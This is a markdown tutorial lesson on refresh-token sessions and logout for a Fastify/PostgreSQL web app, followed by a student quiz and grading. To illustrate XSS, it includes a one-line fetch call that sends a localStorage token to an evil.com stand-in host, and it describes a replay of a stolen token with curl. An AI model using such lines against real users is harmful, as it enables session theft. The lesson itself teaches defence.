# Task 3: Refresh Sessions & Logout (Theory)

> **Where You Are in the 7-Task Journey:**  
> `Task 1: Foundation (DONE)` -> `Task 2: Passwords & JWT (DONE)` -> **`[YOU ARE HERE] Task 3: Refresh Sessions & Logout`** -> `Task 4: Dual-Layer RBAC` -> `Task 5: Google OAuth` -> `Task 6: HashiCorp Vault` -> `Task 7: HTTPS Nginx & Defense`
>
> **What This Lesson Unlocks:** Silent session renewal (**`POST /auth/refresh`**) and real server-side Sign Out (**`POST /auth/logout`** — wires directly to Yasser's `AppNav.jsx`!).  
> **Reading Time:** ~15–20 minutes (6 simple visual steps + real hacker attacks + concrete examples + **5-question quiz** at the bottom!).

---

## Acronym & Keyword Pocket Guide (100% Spelled Out!)

| Term | Stands For | 1-Line Plain English |
| :--- | :--- | :--- |
| **Access Token (JWT)** | **J**SON **W**eb **T**oken | Your short-lived (**15-min**) stateless wristband from Task 2. Lives in Frontend JS RAM; never saved in DB. |
| **Refresh Token** | *(not an acronym)* | A long-lived (**7-day**) random secret ticket used ONLY to request a fresh 15-min Access JWT. Its SHA-256 hash IS saved in PostgreSQL! |
| **TTL** | **T**ime **T**o **L**ive | How long a token stays valid before expiring (15 minutes for Access JWT, 7 days for Refresh Token). |
| **Cookie** | *(HTTP `Set-Cookie` / `Cookie` header)* | A tiny key=value note our server tells Chrome to store and automatically send back on matching requests (you saw these headers in `webserv`!). |
| **`HttpOnly`** | **H**yper**T**ext **T**ransfer **P**rotocol Only | Cookie shield: **JavaScript CANNOT read this cookie** (`document.cookie` hides it!) — defeats XSS token theft! |
| **`Secure`** | *(HTTPS-Only Cookie Flag)* | Cookie shield: Chrome ONLY sends this cookie over encrypted **HTTPS**, never plain HTTP over public Wi-Fi! |
| **`SameSite=Lax`** | *(Same-Origin Cookie Rule)* | Cookie shield: Stops evil external websites from secretly sending your cookie on fake `POST` forms (**defeats CSRF!**). |
| **XSS** | Cross-**S**ite **S**cripting | Hack where an attacker injects malicious JavaScript into your site to steal tokens from a victim's browser. |
| **CSRF** | **C**ross-**S**ite **R**equest **F**orgery | Hack where an evil website tricks your browser into silently firing a request (carrying your cookies!) at SyncSpace. |
| **SHA-256** | **S**ecure **H**ash **A**lgorithm (256-bit) | Super-fast one-way hash. Bad for short human passwords, **PERFECT** for 512-bit random Refresh Tokens! |
| **Entropy** | *(Randomness strength)* | How unpredictable a secret is. 64 random bytes = 512 bits of entropy ($2^{512}$ possibilities — literally unguessable!). |
| **Atomic SQL** | *(All-or-nothing single DB step)* | One single `UPDATE ... WHERE ... RETURNING` statement that PostgreSQL locks internally so two simultaneous requests can't race each other! |

---

## Step 1 — The Big Problem Task 2 Left Unsolved!

Right now, at the end of Task 2, your Auth service works — **but look at TWO huge real-world bugs** if we stopped at Task 2:

```mermaid
flowchart TD
    T2["Task 2 Today:\nONLY 15-minute Stateless Access JWT"] --> B1["Problem 1: Terrible User Experience!\nAlice is watching a 2-hour movie in a SyncSpace room.\nAt minute 15 -> BOOM! Token expires! Kicked back to Sign In!"]
    T2 --> B2["Problem 2: Broken Logout!\nAlice clicks 'Sign Out' on a library computer.\nBecause JWT is stateless, if someone copied her JWT,\nit STILL works until it expires — we have NO server-side session to cancel!"]
    B1 --> SOL["Task 3 Solution: The 2-Token System!\n15-min Access JWT (fast, stateless)\n+ 7-day Refresh Token (HttpOnly cookie + saved hashed in DB!)"]
    B2 --> SOL
```

### Real-Life Analogy: The Resort Hotel (Pool Wristband + Room Safe Ticket)
Think of SyncSpace as a luxury resort hotel:
1. **Access JWT (15 min) = Pool/Cinema Wristband:** Super fast! Staff glances at your wrist without calling the front desk (**stateless**). Expires every 15 minutes so a stolen wristband causes tiny damage.
2. **Refresh Token (7 days) = Locked Vault Ticket at the Front Desk:**
   - Kept inside a locked zip-pocket that nobody else's hand can reach (**`HttpOnly` Cookie**).
   - The Front Desk writes its **fingerprint (`SHA-256`)** in the **Guest Book (`auth.refresh_tokens` table in PostgreSQL)**!
   - When your 15-minute Pool Wristband expires mid-movie, Yasser's Frontend silently walks to the Front Desk (`POST /auth/refresh`), hands over the Vault Ticket -> Front Desk checks the Guest Book, **rips up the old ticket**, writes a **fresh ticket** in the Guest Book (**Rotation!**), and snaps a **brand-new 15-minute Wristband** onto your wrist! Alice never even notices — her movie never stops!
   - When Alice clicks **Sign Out** (`POST /auth/logout`), the Front Desk stamps **`REVOKED`** on her ticket in the Guest Book and tells Chrome to throw away the cookie!

---

## Step 2 — ZERO Confusion: Where Every Single Piece Lives!

Remember how confusing "where does the token live?" was in Task 2 until we drew the exact map? Look at the **4 places** in Task 3 — **memorize this picture**:

```mermaid
flowchart TB
    subgraph BROWSER["Alice's Chrome Browser (Client Side)"]
        JS["Yasser's React JS Memory (RAM)\nHolds: accessToken (15-min JWT)\nDisappears if tab closes"]
        JAR["Chrome Protected Cookie Jar\nHolds: refresh_token (7-day random string)\nFlags: HttpOnly, Secure, SameSite=Lax, Path=/auth\nReact JS CANNOT read this!"]
    end

    subgraph SERVER["Your Docker Containers (Server Side)"]
        FAST["syncspace-auth (Fastify RAM)\nHolds ONLY: JWT_SECRET\n(NEVER stores Access JWTs!)"]
        PG["syncspace-postgres (auth.refresh_tokens)\nHolds ONLY: SHA-256(refresh_token)\n+ user_id + expires_at + revoked_at\n(NEVER stores raw refresh tokens!)"]
    end

    JS -->|"Authorization: Bearer JWT\n(every API call)"| FAST
    JAR -->|"Cookie: refresh_token=...\n(ONLY sent to /auth/refresh & /auth/logout!)"| FAST
    FAST <-->|"Verify / Rotate / Revoke hash"| PG
```

**Look how clean and safe that separation is:**
- **Access JWT:** Lives in **Browser JS RAM** (sent in `Authorization: Bearer ...` header).
- **Raw Refresh Token:** Lives ONLY in **Browser `HttpOnly` Cookie Jar** (automatically sent by Chrome ONLY to `/auth/*` paths!).
- **Hashed Refresh Token (`SHA-256`):** Lives in **PostgreSQL `auth.refresh_tokens`**.

---

## Step 3 — Why Put the Refresh Token in a Cookie With 4 Security Shields?

Suppose someone says: *"Why use cookies? Why not just save `refreshToken` in `localStorage` and send it in JSON?"*

**Meet the 3 Hackers Who Destroy Unprotected Tokens — and the 4 Cookie Shields That Stop Them:**

```mermaid
flowchart LR
    H1["Hacker #1: XSS Script\nInjects JS into webpage to steal tokens"] -->|"BLOCKED BY"| S1["Shield 1: HttpOnly\ndocument.cookie hides the token!\nJS is 100% blind to it!"]
    H2["Hacker #2: Cafe Wi-Fi Sniffer\nReads unencrypted HTTP packets"] -->|"BLOCKED BY"| S2["Shield 2: Secure\nChrome refuses to send cookie\nunless URL is HTTPS!"]
    H3["Hacker #3: Evil Website (CSRF)\nTricks browser into posting to SyncSpace"] -->|"BLOCKED BY"| S3["Shield 3: SameSite=Lax\nChrome blocks cookie on\ncross-site POST requests!"]
    H4["Bonus Minimize Exposure\nDon't attach cookie to every image/CSS!"] -->|"HANDLED BY"| S4["Shield 4: Path=/auth\nChrome ONLY attaches cookie\non /auth/* routes!"]
```

### Concrete Examples of Each Attack!

1. **Attack #1 — XSS (`localStorage` Theft) vs. `HttpOnly`:**
   - Imagine one of your teammates imports a compromised npm chart library, or misses escaping a chat message, letting a hacker run 1 line of JS inside Alice's browser:
     ```js
     // If refreshToken was in localStorage -> GAME OVER! Stolen for 7 days!
     fetch('https://evil.com/steal?t=' + localStorage.getItem('refreshToken'));

     // With HttpOnly cookie -> Hacker tries document.cookie -> gets "" (EMPTY!)
     console.log(document.cookie); // ""  <-- Chrome physically hides HttpOnly cookies from JS!
     ```
2. **Attack #2 — Public Wi-Fi Sniffer vs. `Secure`:**
   - On airport Wi-Fi, anyone watching unencrypted `http://` traffic sees HTTP headers in plain text (just like Wireshark!).
   - With `Secure`, Chrome **refuses** to send `Cookie: refresh_token=...` over `http://` — ONLY over encrypted `https://` (through Dev 5's Nginx on `https://localhost:8443`)!
   - *(Local Dev Note: When testing directly against `http://localhost:4000` with `curl` today, we'll control `secure` with a `COOKIE_SECURE` env flag: `false` on local `http://localhost:4000`, and `true` behind HTTPS Nginx `https://localhost:8443`!)*
3. **Attack #3 — CSRF (Cross-Site Request Forgery) vs. `SameSite=Lax`:**
   - **Real-life story:** Alice is logged into SyncSpace. In Tab 2, she visits `free-movies-click-here.evil.com`. That evil page contains an invisible auto-submitting `<form method="POST" action="https://syncspace.com/api/auth/logout">`!
   - Because cookies are sent *automatically* by Chrome, without `SameSite`, Chrome would happily attach Alice's cookie to the evil website's fake `POST`!
   - With **`SameSite=Lax`**, Chrome looks at where the `POST` came from (`evil.com` != `syncspace.com`) and **strips the cookie completely!** *(Why `Lax` instead of `Strict`? Because in **Task 5: Google OAuth**, Google redirects Alice's browser back via a top-level `GET` navigation — `Strict` breaks OAuth redirects, while `Lax` allows safe top-level `GET` links AND blocks cross-site `POST` attacks!)*

---

## Step 4 — Wait! Why Hash Refresh Tokens With **SHA-256** Instead of **Argon2id**?!

> **🏆 GUARANTEED 42 EVALUATOR TRAP QUESTION!** If you nail this answer during defense, evaluators will immediately know you genuinely understand cryptography!

First: **Why hash the Refresh Token in PostgreSQL AT ALL?**
- Imagine a hacker dumps `auth.refresh_tokens` from a stolen DB backup.
  - **If stored raw (`"rT9xK2m..."`):** Hacker pastes `"rT9xK2m..."` into `curl -b "refresh_token=rT9xK2m..." -X POST /auth/refresh` -> **instant Access JWT for every logged-in user!**
  - **If stored as `SHA-256("rT9xK2m...")` (`"7c91e3a..."`):** If the hacker pastes `"7c91e3a..."` into the cookie, Fastify hashes *that* again (`SHA-256("7c91e3a...")`) -> completely different hash -> **`401 Unauthorized`!**

Second: **"Wait — in Task 2 you warned me NEVER use SHA-256 for passwords because GPUs crack it in 1 second! Why IS SHA-256 100% safe for Refresh Tokens?!"**

Look at the exact math side by side:

| What We're Hashing | Who Created It? | Possible Combinations | Can a GPU `for`-loop Guess It? | Best Hash Algorithm |
| :--- | :--- | :--- | :--- | :--- |
| **User Password** (`"SyncSpace123"`) | A human brain | Tiny dictionary (~$10^9$ common words) | **YES — in 1 second with SHA-256!** | **Argon2id** (slow + 64 MB RAM) |
| **Refresh Token** (`crypto.randomBytes(64)`) | OS cryptographically secure RNG (`512 bits`) | **$2^{512} \approx 1.3 \times 10^{154}$** *(more than all atoms in the universe, squared!)* | **MATHEMATICALLY IMPOSSIBLE!** Even 1 billion GPUs for 100 billion years = 0% chance! | **SHA-256** (instant 0.001ms lookup, indexed `UNIQUE` in SQL!) |

**Bonus advantage of SHA-256 here:** Because SHA-256 is deterministic (same input -> exact same hash every time, no random salt needed for a 512-bit random secret!), PostgreSQL can find the row in **O(1) instant index lookup** via `WHERE token_hash = $1`!

---

## Step 5 — Tracing `POST /auth/refresh` (Rotation + Atomic Race-Condition Shield!)

What happens when Alice's 15-minute Access JWT expires and Yasser's Frontend calls `POST /auth/refresh`?

```mermaid
flowchart TD
    REQ["1. Browser calls POST /auth/refresh\n(Chrome auto-sends Cookie: refresh_token=RAW_T1)"] --> CHK1{"Cookie present?"}
    CHK1 -->|"No"| E401A["401 Unauthorized"]
    CHK1 -->|"Yes"| HASH["2. Compute HASH_T1 = SHA-256(RAW_T1)"]
    HASH --> ATOM["3. ATOMIC SQL in auth.refresh_tokens:\nUPDATE auth.refresh_tokens\nSET revoked_at = NOW()\nWHERE token_hash = $1\n  AND revoked_at IS NULL\n  AND expires_at > NOW()\nRETURNING user_id"]
    ATOM --> FOUND{"Did UPDATE\nreturn 1 row?"}
    FOUND -->|"0 rows!\n(Invalid, expired,\nor ALREADY revoked!)"| E401B["Clear cookie\n401 Unauthorized"]
    FOUND -->|"1 row! (user_id)\nOld token T1 is NOW DEAD!"| USER["4. SELECT fresh user from auth.users\n(gets latest global_role!)"]
    USER --> MINT["5. Mint BRAND-NEW:\n- New 15-min Access JWT\n- New 7-day Refresh Token T2 -> INSERT SHA-256(T2)"]
    MINT --> RESP["6. Reply 200 OK { accessToken, user }\n+ Set-Cookie: refresh_token=RAW_T2 (HttpOnly!)"]
```

### Why Step 3 Uses **ONE Atomic `UPDATE ... RETURNING`** (Not `SELECT` Then `UPDATE`!)
Remember **`ft_transcendence.pdf` p. 8 (Mandatory Multi-User Concurrency — No Race Conditions!)**!

Watch what goes wrong if you build it the **WRONG way** (`SELECT` first, then `UPDATE`):
- Alice has 2 browser tabs open. Both tabs' 15-minute JWT expires at the exact same millisecond. Both tabs fire `POST /auth/refresh` with `T1` simultaneously!
  - **WRONG Way (`SELECT` then `UPDATE`):**
    1. Tab 1 runs `SELECT` -> sees `revoked_at IS NULL` -> *"Cool, valid!"*
    2. Tab 2 runs `SELECT` (0.1ms later, before Tab 1 ran `UPDATE`!) -> ALSO sees `revoked_at IS NULL` -> *"Cool, valid!"*
    3. Both Tab 1 and Tab 2 mint new tokens -> **RACE CONDITION!** (And an attacker could replay one refresh token 50 times in parallel!)
  - **ATOMIC SQL Way (`UPDATE ... WHERE token_hash = $1 AND revoked_at IS NULL RETURNING user_id`):**
    1. PostgreSQL automatically places a **row lock** during `UPDATE`!
    2. Tab 1 grabs the lock, sets `revoked_at = NOW()`, and gets back `1 row (user_id)` -> succeeds!
    3. Tab 2 arrives 0.1ms later, waits for the lock, sees `revoked_at` is NO LONGER `NULL`, and gets back **`0 rows`** -> rejected cleanly!
    - **1 single SQL statement -> ZERO race conditions, ZERO extra database round-trips!**

### Bonus: What About Refresh Rotation?
Notice Step 3 + Step 5 **already give you Refresh Token Rotation automatically** in ~10 lines of code!
- Every time Alice refreshes, **Token #1 is permanently revoked** and replaced by **Token #2**!
- Even better: Step 4 fetches Alice's **fresh `global_role`** from `auth.users` — so if an `ADMIN` promoted or demoted Alice 5 minutes ago, her brand-new Access JWT immediately reflects her new role!

---

## Step 6 — Tracing `POST /auth/logout` (Real Server-Side Sign Out!)

```mermaid
flowchart LR
    REQ["1. User clicks 'Sign Out'\nPOST /auth/logout\n(Cookie: refresh_token=RAW_T)"] --> HAS{"Cookie\npresent?"}
    HAS -->|"Yes"| REV["2. Compute SHA-256(RAW_T)\nUPDATE auth.refresh_tokens\nSET revoked_at = NOW()\nWHERE token_hash = $1"]
    HAS -->|"No"| CLR["3. reply.clearCookie('refresh_token', { path: '/auth' })"]
    REV --> CLR
    CLR --> OK["4. Reply 200 OK { message: 'Logged out' }\n(Frontend also drops Access JWT from JS RAM!)"]
```

**Look what happens if a hacker saved a copy of Alice's `refresh_token` BEFORE she logged out:**
- Alice clicks Sign Out -> `revoked_at` is now set in PostgreSQL!
- 10 minutes later, the hacker tries `POST /auth/refresh` with the stolen cookie -> our Atomic `UPDATE ... WHERE revoked_at IS NULL` returns **`0 rows` -> `401 Unauthorized`**! The stolen session is **100% DEAD!**

---

## High-Level Preview: How Tiny & Clean Task 3 Practice Is!

Look how much we **REUSE** from Tasks 1 & 2 (we only install **1** tiny official Fastify plugin: `@fastify/cookie`!):

| File | Status | What Changes in Task 3 |
| :--- | :--- | :--- |
| `package.json` | **[REUSED]** | Add `@fastify/cookie` (ONLY 1 new package — `node:crypto` for `randomBytes` & `sha256` is already built into Node 22!) |
| `src/migrations/001_init_auth_schema.sql` | **[REUSED]** | Add `auth.refresh_tokens` table (`id`, `user_id`, `token_hash UNIQUE`, `expires_at`, `revoked_at`, `created_at`) |
| `src/config.js` | **[REUSED]** | Add `cookieSecure` (`COOKIE_SECURE` env flag: `false` on local HTTP, `true` behind HTTPS Nginx!) |
| `src/security/hashing.js` | **[REUSED]** | Add 2 tiny 3-line functions using built-in `node:crypto`: `generateRefreshToken()` & `hashToken(raw)` |
| `src/app.js` | **[REUSED]** | Register `@fastify/cookie` (1 line!) & pass `config` where needed |
| `src/routes/auth.js` | **[REUSED]** | Update `POST /auth/login` to ALSO set the `HttpOnly` refresh cookie + add **`POST /auth/refresh`** & **`POST /auth/logout`**! |

**Live Hack Labs Waiting for You in Task 3 Practice:**
- **Lab A (Cookie Jar & DB Proof):** Log in with `curl -c cookies.txt`, open `cookies.txt` to see the `#HttpOnly_` flag live, then check `psql` on `auth.refresh_tokens` to prove the raw token from `cookies.txt` is **NOT** in PostgreSQL (only its SHA-256 hash!).
- **Lab B (Rotation & Stolen Replay Test!):** Save a copy of `cookies.txt` as `stolen.txt` -> call `POST /auth/refresh` with `cookies.txt` (gets fresh JWT + rotates cookie!) -> NOW try replaying `stolen.txt` as a hacker -> watch Fastify kill it with **`401 Unauthorized`**!
- **Lab C (Real Logout):** Call `POST /auth/logout`, then try `POST /auth/refresh` with your old cookie -> **`401 Unauthorized`**!

---

## 4 Killer Sentences to Drop in Your 42 Evaluation Defense

Memorize the *idea* behind these 4 lines (you already understand all 4!):
1. *"We split authentication into a short-lived 15-minute stateless Access JWT in JS memory and a 7-day stateful Refresh Token in an `HttpOnly`, `Secure`, `SameSite=Lax` cookie — giving us fast stateless API verification AND real server-side logout."*
2. *"We hash passwords with Argon2id because humans pick guessable passwords, but we hash Refresh Tokens with SHA-256 because a 512-bit `crypto.randomBytes(64)` token has $2^{512}$ entropy — mathematically unguessable even by GPUs, and fast for `UNIQUE` index lookups."*
3. *"Refresh rotation uses a single atomic `UPDATE ... WHERE token_hash = $1 AND revoked_at IS NULL RETURNING user_id` query so concurrent requests from multiple tabs or replay attacks can never race."*
4. *"We use `SameSite=Lax` instead of `Strict` so cross-site `POST` CSRF attacks are blocked while top-level `GET` OAuth 2.0 callback redirects from Google still work cleanly."*

---

## Task 3 Validation Quiz (5 Short Questions — Answer Right Below Each!)

*(Answer in your own simple words right below each question. If you scroll up, just note it honestly — once validated, we jump straight into **Task 3: Refresh Sessions & Logout (Practice)**!)*

1. **Where Do Both Tokens Live?** After Alice logs in:
   - Where is her **Access JWT** stored, and how does Chrome send it to `/auth/me`?
   - Where is her **Refresh Token** stored, and what is stored inside PostgreSQL's `auth.refresh_tokens` table?

answer:
Access JWT: stored in the frontend react.js RAM in her side. whene the front requests `/auth/me` it sends the JWT with it in the requests body.
Refresh Token: stored in her browser plain text but very secured with secure, http_onlly, Saemsite:Lax. and stored as a SHA-256 hash in my data base.
in the data base we store the token hash with time revoked and user id. no need to mention all 

2. **The 3 Cookie Shields:** Match each hacker attack to the exact cookie attribute that stops it (`HttpOnly`, `Secure`, or `SameSite=Lax`) and explain *why* in 1 short sentence each:
   - **(a)** An evil script injected via XSS tries to read the refresh token with `document.cookie` ->
   - **(b)** Someone sniffing unencrypted coffee-shop Wi-Fi tries to read the cookie ->
   - **(c)** An evil website tricks Chrome into firing a hidden cross-site `POST` to SyncSpace ->

answer:
a: HttpOnly: because it prevents the frontend js from reading the token from `document.cookie`
b: Secure: forces the browser to only send the token if protocol is htpps.
c: SameSite=Lax: accept only request comming from syncspace.com as an example. (no need to talk about google and Strict case)

3. **The 42 Evaluator Trap (Argon2id vs. SHA-256):** In Task 2 we said **NEVER** use SHA-256 for user passwords. Why IS it 100% safe to use SHA-256 to hash our Refresh Tokens in PostgreSQL?

answer:
our token is not made of a regular word that exists in some dectionary, it is a 512 bit token, hackers chance to guess it is ~0%

4. **Atomic SQL vs. Multi-Tab Race Condition:** Why is running ONE `UPDATE ... WHERE token_hash = $1 AND revoked_at IS NULL RETURNING user_id` strictly safer than running `SELECT` first and `UPDATE` second?

answer:
if alice opens two tabs, the two tabs will send a refresh request at the same time, then both will select and update, and the update will take effect twice. a data race will happen.

5. **Real Logout:** Suppose a hacker copied Alice's Refresh Token cookie BEFORE Alice clicked "Sign Out" (`POST /auth/logout`). What happens when the hacker tries to use that stolen cookie 5 minutes after Alice logged out?

answer:
he will get 401 Unauthorized, because we revoke the token at logout.
(Don't we remove the token or delete it from the database? why we set revoked_at instead of deleting it)


---

## Grading & Corrections (`4.7 / 5` — 94% — PASSED! Zero Scroll-Ups!)

| Q# | Score | Verdict & Notes |
| :-: | :-: | :--- |
| **1** | **0.8 / 1** | **Almost 10/10 — 1 tiny fix:** `GET /auth/me` has no body; the Access JWT is sent in the **`Authorization: Bearer <accessToken>` HTTP header** (not the request body!). Everything about React JS RAM, the browser's protected Refresh Token cookie, and storing the `SHA-256` hash + metadata in PostgreSQL is **100% spot on**! |
| **2** | **1.0 / 1** | **Perfect!** All three shields (`HttpOnly`, `Secure`, `SameSite=Lax`) matched and explained cleanly. *(Tiny detail on `c`: it is **Chrome** itself that blocks attaching the cookie on cross-site `POST` requests from `evil.com`!)* |
| **3** | **1.0 / 1** | **10/10!** Exact right reason: 512 bits of pure randomness ($2^{512}$) isn't in any dictionary, so brute-force odds are effectively 0%. |
| **4** | **0.9 / 1** | **Great!** You nailed the 2-tab data race on `SELECT` -> `UPDATE`. Just remember *why* one atomic `UPDATE` fixes it: PostgreSQL puts a **row lock** on that row while updating, so strictly ONE tab gets `1 row` back and the second tab gets `0 rows`! |
| **5** | **1.0 / 1** | **10/10 — plus answer to your sharp question (`revoked_at` vs `DELETE`)!** Setting `revoked_at = NOW()` instead of deleting gives you **2 security superpowers**: (1) **Audit history** (you know *when* a user logged out or rotated a session), and (2) **Theft detection** — if you `DELETE` the row, a replayed stolen token looks like random garbage; keeping `revoked_at` lets the server recognize *"wait, someone just replayed an already-revoked real token — account might be compromised!"* *(Old expired rows can simply be cleaned up later with a periodic cleanup query.)* |


---

## Grading & Corrections (`4.7 / 5` — 94% — PASSED! Zero Scroll-Ups!)

| Q# | Score | Verdict & Notes |
| :-: | :-: | :--- |
| **1** | **0.8 / 1** | **Almost 10/10 — 1 tiny fix:** `GET /auth/me` has no body; the Access JWT is sent in the **`Authorization: Bearer <accessToken>` HTTP header** (not the request body!). Everything about React JS RAM, the browser's protected Refresh Token cookie, and storing the `SHA-256` hash + metadata in PostgreSQL is **100% spot on**! |
| **2** | **1.0 / 1** | **Perfect!** All three shields (`HttpOnly`, `Secure`, `SameSite=Lax`) matched and explained cleanly. *(Tiny detail on `c`: it is **Chrome** itself that blocks attaching the cookie on cross-site `POST` requests from `evil.com`!)* |
| **3** | **1.0 / 1** | **10/10!** Exact right reason: 512 bits of pure randomness ($2^{512}$) isn't in any dictionary, so brute-force odds are effectively 0%. |
| **4** | **0.9 / 1** | **Great!** You nailed the 2-tab data race on `SELECT` -> `UPDATE`. Just remember *why* one atomic `UPDATE` fixes it: PostgreSQL puts a **row lock** on that row while updating, so strictly ONE tab gets `1 row` back and the second tab gets `0 rows`! |
| **5** | **1.0 / 1** | **10/10 — plus answer to your sharp question (`revoked_at` vs `DELETE`)!** Setting `revoked_at = NOW()` instead of deleting gives you **2 security superpowers**: (1) **Audit history** (you know *when* a user logged out or rotated a session), and (2) **Theft detection** — if you `DELETE` the row, a replayed stolen token looks like random garbage; keeping `revoked_at` lets the server recognize *"wait, someone just replayed an already-revoked real token — account might be compromised!"* *(Old expired rows can simply be cleaned up later with a periodic cleanup query.)* |
